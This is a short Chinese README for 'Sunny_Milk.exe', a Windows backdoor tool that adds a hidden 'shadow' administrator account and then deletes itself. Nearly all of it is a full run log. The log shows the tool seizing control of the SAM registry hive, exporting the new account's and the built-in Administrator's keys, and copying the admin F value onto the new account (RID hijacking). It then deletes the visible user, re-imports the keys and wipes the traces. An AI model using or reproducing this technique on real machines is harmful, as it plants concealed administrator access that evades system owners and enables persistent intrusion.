# 桑尼米尔克

自动添加Administrator的影子账户
执行成功后会删除自身

使用例:
```powershell
PS C:\Users\username$\Desktop> .\Sunny_Milk.exe
开始运行back_door_username(add a '$' is better):
back_door_pwd: Passwd123
you have set milk$:Passwd123
命令成功完成。

命令成功完成。

命令成功完成。

Successfully set full control for Administrators on HKEY_LOCAL_MACHINE\SAM\SAM
get user name path: SAM\SAM\Domains\Account\Users\Names\milk$
get hkey type :3EA
hexstring: 000003EA
get user id path: SAM\SAM\Domains\Account\Users\000003EA
执行命令: reg export "HKEY_LOCAL_MACHINE\SAM\SAM\Domains\Account\Users\000003EA" "C:\Users\username$\Desktop\userid.reg" /y
操作成功完成。
成功导出注册表项到: C:\Users\username$\Desktop\userid.reg
执行命令: reg export "HKEY_LOCAL_MACHINE\SAM\SAM\Domains\Account\Users\000001F4" "C:\Users\username$\Desktop\adminid.reg" /y
操作成功完成。
成功导出注册表项到: C:\Users\username$\Desktop\adminid.reg
执行命令: reg export "HKEY_LOCAL_MACHINE\SAM\SAM\Domains\Account\Users\Names\milk$" "C:\Users\username$\Desktop\username.reg" /y
操作成功完成。
成功导出注册表项到: C:\Users\username$\Desktop\username.reg
开始处理注册表文件...
源文件: userid.reg
目标F值文件: adminid.reg
找到源F值长度: 263
找到目标F值长度: 263
成功: 替换完成，已保存到 userid_modified.reg
执行命令: net user milk$ /del
命令成功完成。

删除用户成功
操作成功完成。
成功导入注册表文件: C:\Users\username$\Desktop\userid_modified.reg
导入userid_modified.reg成功！
操作成功完成。
成功导入注册表文件: C:\Users\username$\Desktop\username.reg
导入username.reg成功！
已删除文件: userid_modified.reg
已删除文件: userid.reg
已删除文件: adminid.reg
已删除文件: username.reg
PS C:\Users\username$\Desktop>
```
